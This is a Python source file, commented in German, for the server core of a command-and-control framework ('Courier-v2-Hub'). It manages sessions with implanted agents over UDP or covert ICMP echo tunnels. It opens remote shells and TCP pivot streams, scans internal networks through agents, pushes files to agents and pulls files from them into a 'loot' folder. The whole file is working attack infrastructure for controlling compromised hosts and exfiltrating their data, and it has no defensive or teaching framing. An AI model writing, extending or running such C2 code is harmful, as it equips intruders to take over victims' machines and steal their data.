"""Courier-v2-Hub: asyncio-Kern fuer den C2 (Transporte, Sessions, Streams, Pivot).

Haelt bewusst keine UI-Logik: alles laeuft ueber Ereignisse (publish) und Futures,
damit Web-UI, SOCKS-Server und Port-Forward denselben Unterbau nutzen.
"""
import asyncio
import os
import socket
import struct
import time

from . import proto as P


def now():
    return time.monotonic()


def _tag(token, seq):
    return P.tag_for(token, seq)


class Outbox:
    def __init__(self):
        self.seq = 1
        self.items = []            # [seq, Frame, versuche, faellig, gesendet]

    def add(self, typ, sid, flags, body, token):
        seq = self.seq
        self.seq = (self.seq + 1) & 0xFFFF or 1
        fr = P.Frame(typ, sid, flags, seq, 0, _tag(token, seq), body)
        self.items.append([seq, fr, 0, now(), False])

    def ack(self, ack):
        self.items = [it for it in self.items if it[0] >= ack]


class Stream:
    """Ein multiplexter Stream (pty oder tcp) zu einem Agenten."""

    def __init__(self, hub, session, sid, kind, target):
        self.hub, self.session, self.sid = hub, session, sid
        self.kind, self.target = kind, target
        self.created = now()
        self.closed = False
        self.web = False
        self.paused = False
        self.pre = bytearray()
        self.consumer = asyncio.Queue(maxsize=256)
        self.open_fut = asyncio.get_running_loop().create_future()
        self.relay = None          # optionaler Callback fuer Pivot-Sockets

    def feed(self, data):
        if self.consumer.full():
            try:
                self.consumer.get_nowait()
            except asyncio.QueueEmpty:
                pass
        self.consumer.put_nowait(data)
        if not self.web:
            return
        if self.paused:
            if len(self.pre) < 65536:
                self.pre += data
            return
        self.hub.publish(t="stream", sid=self.session.short, ssid=self.sid, d=data)

    def resume(self):
        self.paused = False
        if self.pre:
            data = bytes(self.pre)
            self.pre.clear()
            self.hub.publish(t="stream", sid=self.session.short, ssid=self.sid, d=data)

    def finish(self):
        if self.closed:
            return
        self.closed = True
        self.consumer.put_nowait(None)
        if not self.open_fut.done():
            self.open_fut.set_exception(ConnectionError("Stream vor OPENOK geschlossen"))
        self.hub.stream_closed(self)


class Session:
    def __init__(self, hub, cid, addr):
        self.hub, self.cid, self.addr = hub, cid, addr
        self.token = struct.unpack(">I", os.urandom(4))[0]
        self.meta = {}
        self.seen = now()
        self.pong = now()
        self.expect = 1
        self.ack_next = 0
        self.out = Outbox()
        self.streams = {}
        self.xfer = None
        self.file_fut = None

    @property
    def short(self):
        return self.cid.hex()

    def info(self):
        return {"id": self.short, "addr": self.addr[0], "port": self.addr[1],
                "meta": self.meta, "idle": round(now() - self.seen, 1),
                "streams": sorted(self.streams)}


class UdpTransport:
    name = "udp"

    def __init__(self, hub, port, bind):
        self.hub, self.port, self.bind = hub, port, bind
        self.transport = None

    async def start(self):
        loop = asyncio.get_running_loop()
        self.transport, _ = await loop.create_datagram_endpoint(
            lambda: _UdpProto(self.hub), local_addr=(self.bind, self.port))
        self.port = self.transport.get_extra_info("sockname")[1]

    def send(self, data, addr):
        self.transport.sendto(data, addr)


class _UdpProto(asyncio.DatagramProtocol):
    def __init__(self, hub):
        self.hub = hub

    def datagram_received(self, data, addr):
        asyncio.ensure_future(self.hub.on_datagram(data, addr))


class IcmpTransport:
    """Echo-Requests/-Replies als Traeger (root auf dem C2-Host erforderlich)."""

    name = "icmp"
    ECHO_REQ, ECHO_REP = 8, 0

    def __init__(self, hub):
        self.hub = hub
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        self.sock.setblocking(False)
        try:
            self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1 << 20)
        except OSError:
            pass

    async def start(self):
        asyncio.get_running_loop().add_reader(self.sock, self._readable)

    def _readable(self):
        for _ in range(200):
            try:
                raw, addr = self.sock.recvfrom(4096)
            except OSError:
                return
            ihl = (raw[0] & 0x0F) * 4
            icmp = raw[ihl:]
            if (len(icmp) < 10 or icmp[0] != self.ECHO_REQ
                    or icmp[4:6] != b"CR" or icmp[8:10] != P.MAGIC):
                continue
            off = 8
            while off + P.HDR.size <= len(icmp):
                ln = struct.unpack(">H", icmp[off + 13:off + 15])[0]
                if off + P.HDR.size + ln > len(icmp):
                    break
                frame = icmp[off:off + P.HDR.size + ln]
                asyncio.ensure_future(self.hub.on_datagram(frame, addr))
                off += P.HDR.size + ln

    @staticmethod
    def _csum(data):
        if len(data) % 2:
            data += b"\x00"
        total = sum(struct.unpack(">%dH" % (len(data) // 2), data))
        while total >> 16:
            total = (total & 0xFFFF) + (total >> 16)
        return (~total) & 0xFFFF

    def send(self, data, addr):
        head = struct.pack(">BBHHH", self.ECHO_REP, 0, 0, 0x5243, 1)   # ident "RC"
        packet = head + data
        packet = packet[:2] + struct.pack(">H", self._csum(packet)) + packet[4:]
        try:
            self.sock.sendto(packet, addr)
        except OSError:
            pass


class Hub:
    def __init__(self, transport=None, loot="loot"):
        self.t = transport
        self.loot = loot
        self.sessions = {}
        self.subs = set()
        self._tick_task = None
        os.makedirs(self.loot, exist_ok=True)

    # ---------- Ereignisse ----------
    def publish(self, **evt):
        evt.setdefault("ts", time.time())
        for q in list(self.subs):
            if q.full():
                try:
                    q.get_nowait()
                except asyncio.QueueEmpty:
                    pass
            q.put_nowait(evt)

    def subscribe(self) -> asyncio.Queue:
        q = asyncio.Queue(maxsize=512)
        self.subs.add(q)
        return q

    def unsubscribe(self, q):
        self.subs.discard(q)

    # ---------- Lifecycle ----------
    async def start(self):
        await self.t.start()
        self._tick_task = asyncio.create_task(self._tick())

    async def stop(self):
        if self._tick_task:
            self._tick_task.cancel()

    # ---------- Session-Suche ----------
    def by_id(self, short):
        return self.sessions.get(bytes.fromhex(short))

    def by_addr(self, addr):
        for s in self.sessions.values():
            if s.addr == addr:
                return s
        return None

    # ---------- Senden ----------
    def send(self, s, typ, body=b"", sid=0, flags=0):
        s.out.add(typ, sid, flags, body, s.token)
        self.pump(s)

    def send_ack(self, s):
        """ACKs sind unsequenziert (seq 0) und gehen direkt raus."""
        fr = P.Frame(P.T_ACK, 0, 0, 0, s.ack_next, _tag(s.token, 0), b"")
        try:
            self.t.send(fr.pack(), s.addr)
        except OSError:
            pass

    def send_ackhello(self, s):
        reset = getattr(self.t, "reset", None)
        if reset:
            reset(s.addr)
        fr = P.Frame(P.T_ACKHELLO, 0, 0, 0, 0, _tag(s.token, 0),
                     struct.pack(">I", s.token))
        try:
            self.t.send(fr.pack(), s.addr)
        except OSError:
            pass

    def pump(self, s):
        t = now()
        retry = getattr(self.t, "retry", P.RETRY)
        mtries = getattr(self.t, "tries", P.MAX_TRIES)
        if self.t.name == "icmp":
            train = bytearray()
            for it in s.out.items[:P.WINDOW]:
                seq, fr, tries, due, sent = it
                if sent and due > t:
                    break
                if sent and tries >= mtries:
                    s.out.items.remove(it)
                    self.publish(t="warn", sid=s.short, msg=f"Frame {seq} verworfen")
                    continue
                fr.ack = s.ack_next
                pkt = fr.pack()
                if len(train) + len(pkt) > 1400:
                    break
                train += pkt
                it[2], it[3], it[4] = tries + 1, t + retry, True
            if train:
                self.t.send(bytes(train), s.addr)
            return

        for it in s.out.items[:P.WINDOW]:
            seq, fr, tries, due, sent = it
            if sent and due > t:
                continue
            if sent and tries >= mtries:
                s.out.items.remove(it)
                self.publish(t="warn", sid=s.short, msg=f"Frame {seq} verworfen")
                continue
            fr.ack = s.ack_next
            self.t.send(fr.pack(), s.addr)
            it[2], it[3], it[4] = tries + 1, t + retry, True

    async def _tick(self):
        while True:
            await asyncio.sleep(0.05)
            t = now()
            for s in list(self.sessions.values()):
                if t - s.seen > P.TTL:
                    self.publish(t="session", gone=s.short)
                    await self.drop(s)
                    continue
                if t - s.pong > P.PING and not s.out.items:
                    s.out.add(P.T_PING, 0, 0, b"", s.token)
                    s.pong = t
                self.pump(s)

    # ---------- Frames ----------
    async def on_datagram(self, raw, addr):
        fr = P.Frame.unpack(raw)
        if not fr:
            return
        if fr.type == P.T_HELLO:
            if len(fr.body) < 6 or fr.body[0] != P.VERSION:
                self.publish(t="warn", msg="Agent mit anderer Protokollversion")
                return
            cid = fr.body[1:5]
            parts = fr.body[5:].decode(errors="replace").split("\x00")
            meta = dict(zip(("host", "user", "os", "arch"), parts))
            s = self.sessions.get(cid)
            fresh = s is None
            if fresh:
                s = Session(self, cid, addr)
                self.sessions[cid] = s
            s.addr = addr
            s.seen = s.pong = now()
            s.expect, s.ack_next, s.out = 1, 0, Outbox()
            for st in list(s.streams.values()):
                st.finish()
            s.streams.clear()
            s.pty = None
            s.xfer = None
            s.meta = {k: v for k, v in meta.items() if v}
            self.publish(t="session", session=s.info())
            self.send_ackhello(s)
            self.pump(s)
            return

        s = self.by_addr(addr)
        if not s:
            return
        s.seen = now()
        if fr.tag != _tag(s.token, fr.seq):
            return
        if fr.ack:
            s.out.ack(fr.ack)

        if fr.seq == 0 and fr.type in (P.T_ACK, P.T_ACKHELLO):
            return                                   # unsequenziert, nur ack
        if fr.seq != s.expect:
            if (fr.seq - s.expect) & 0xFFFF < 0x8000:
                return                               # Luecke -> Retransmit abwarten
            self.send_ack(s)                         # Duplikat bestaetigen
            return
        s.expect = (s.expect + 1) & 0xFFFF or 1
        s.ack_next = s.expect
        if fr.type != P.T_ACK:
            self.send_ack(s)

        if fr.type == P.T_PING:
            s.pong = now()
            s.out.add(P.T_PONG, 0, 0, b"", s.token)
            self.pump(s)
        elif fr.type == P.T_BYE:
            self.publish(t="session", gone=s.short)
            await self.drop(s)
        elif fr.type == P.T_STREAM:
            st = s.streams.get(fr.sid)
            if st:
                st.feed(fr.body)
        elif fr.type in (P.T_OPENOK, P.T_OPENERR):
            st = s.streams.get(fr.sid)
            if st and not st.open_fut.done():
                if fr.type == P.T_OPENOK:
                    st.open_fut.set_result(st)
                else:
                    st.open_fut.set_exception(
                        ConnectionError(fr.body.decode(errors="replace") or "abgelehnt"))
        elif fr.type == P.T_CLOSE:
            st = s.streams.get(fr.sid)
            if st:
                st.finish()
        elif fr.type == P.T_OUT:
            self._on_out(s, fr)
        self.pump(s)

    def _on_out(self, s, fr):
        if fr.flags & P.F_START and fr.body.startswith(b"XFER-OUT "):
            try:
                name, size, digest = fr.body[9:].decode(errors="replace").split(" ", 2)
                s.xfer = {"name": os.path.basename(name) or "dump.bin", "size": int(size),
                          "hash": digest, "parts": [], "got": 0,
                          "h": 0xCBF29CE484222325}
            except ValueError:
                self.publish(t="warn", sid=s.short, msg="kaputte XFER-Ankuendigung")
                return
            self.publish(t="xfer", sid=s.short, name=s.xfer["name"],
                         size=s.xfer["size"], state="start")
            return
        if s.xfer is not None:
            x = s.xfer
            x["parts"].append(fr.body)
            x["got"] += len(fr.body)
            for b in fr.body:
                x["h"] = ((x["h"] ^ b) * 0x100000001B3) & 0xFFFFFFFFFFFFFFFF
            if fr.flags & P.F_LAST:
                self._finish_xfer(s)
            return
        if fr.body.startswith(b"XFER-IN "):
            self.publish(t="xfer_in", sid=s.short, msg=fr.body[8:].decode(errors="replace"))
            return
        self.publish(t="out", sid=s.short, d=fr.body.decode(errors="replace"))

    def _finish_xfer(self, s):
        x = s.xfer
        s.xfer = None
        data = b"".join(x["parts"])
        ok = (len(data) == x["size"] and f"{x['h']:016x}" == x["hash"])
        if ok:
            with open(os.path.join(self.loot, x["name"]), "wb") as fh:
                fh.write(data)
        self.publish(t="xfer", sid=s.short, name=x["name"], size=len(data),
                     state="done" if ok else "error")
        if s.file_fut and not s.file_fut.done():
            if ok:
                s.file_fut.set_result((x["name"], data))
            else:
                s.file_fut.set_exception(ValueError("Pruefsumme/Groesse falsch"))

    # ---------- Streams ----------
    def _alloc_sid(self, s):
        for sid in range(1, P.MAX_SID + 1):
            if sid not in s.streams:
                return sid
        raise RuntimeError("keine freien Stream-IDs")

    async def open_stream(self, s, kind, target="", timeout=8.0):
        sid = self._alloc_sid(s)
        st = Stream(self, s, sid, kind, target)
        s.streams[sid] = st
        self.send(s, P.T_OPEN, bytes([kind]) + target.encode(), sid=sid)
        try:
            await asyncio.wait_for(asyncio.shield(st.open_fut), timeout)
        except BaseException:
            if st.session.streams.get(st.sid) is st:
                del st.session.streams[st.sid]
            self.send(s, P.T_CLOSE, b"", sid=st.sid)
            raise
        self.publish(t="stream", sid=s.short, ssid=sid, kind=kind,
                     target=target, state="open")
        return st

    async def open_pty(self, s, timeout=8.0):
        return await self.open_stream(s, P.K_PTY, "", timeout)

    def close_stream(self, st):
        if st.session.streams.get(st.sid) is st:
            del st.session.streams[st.sid]
            self.send(st.session, P.T_CLOSE, b"", sid=st.sid)
        st.finish()

    def stream_closed(self, st):
        if st.session.streams.get(st.sid) is st:
            del st.session.streams[st.sid]
        if getattr(st.session, "pty", None) is st:
            st.session.pty = None
        self.publish(t="stream", sid=st.session.short, ssid=st.sid,
                     kind=st.kind, state="closed")

    def write_stream(self, st, data):
        for off in range(0, len(data), 1000):
            self.send(st.session, P.T_STREAM, data[off:off + 1000], sid=st.sid)

    # ---------- Dateien ----------
    def push_file(self, s, name, data):
        self.send(s, P.T_DATA, f"put {name} {len(data)} {P.fnv64(data):016x}".encode())
        if not data:
            self.send(s, P.T_DATA, b"", flags=P.F_START | P.F_LAST)
            return
        for off in range(0, len(data), 1000):
            chunk = data[off:off + 1000]
            flags = (P.F_START if off == 0 else 0) | \
                    (P.F_LAST if off + 1000 >= len(data) else 0)
            self.send(s, P.T_DATA, chunk, flags=flags)

    async def request_file(self, s, path, timeout=30.0):
        if s.file_fut and not s.file_fut.done():
            s.file_fut.set_exception(ConnectionError("durch neuen Download ersetzt"))
        s.xfer = None
        s.file_fut = asyncio.get_running_loop().create_future()
        self.send(s, P.T_DATA, f"get {path}".encode())
        try:
            return await asyncio.wait_for(asyncio.shield(s.file_fut), timeout)
        except asyncio.TimeoutError:
            raise ConnectionError("keine Antwort vom Agenten (Pfad?)")
        finally:
            s.file_fut = None
            s.xfer = None

    # ---------- Scan ----------
    async def scan(self, s, hosts, ports, timeout=3.0, conc=8):
        sem = asyncio.Semaphore(conc)
        self.publish(t="scan_start", sid=s.short, total=len(hosts) * len(ports))

        async def probe(host, port):
            async with sem:
                try:
                    st = await self.open_stream(s, P.K_TCP, f"{host}:{port}", timeout)
                except Exception as exc:
                    self.publish(t="scan", sid=s.short, host=host, port=port, open=False)
                    return
                self.publish(t="scan", sid=s.short, host=host, port=port, open=True)
                self.close_stream(st)

        await asyncio.gather(*(probe(h, p) for h in hosts for p in ports))
        self.publish(t="scan_done", sid=s.short)

    # ---------- Sonstiges ----------
    def verb(self, s, line):
        self.send(s, P.T_DATA, line.encode())

    async def drop(self, s):
        for st in list(s.streams.values()):
            self.close_stream(st)
        if s.file_fut and not s.file_fut.done():
            s.file_fut.set_exception(ConnectionError("Session beendet"))
        self.sessions.pop(s.cid, None)

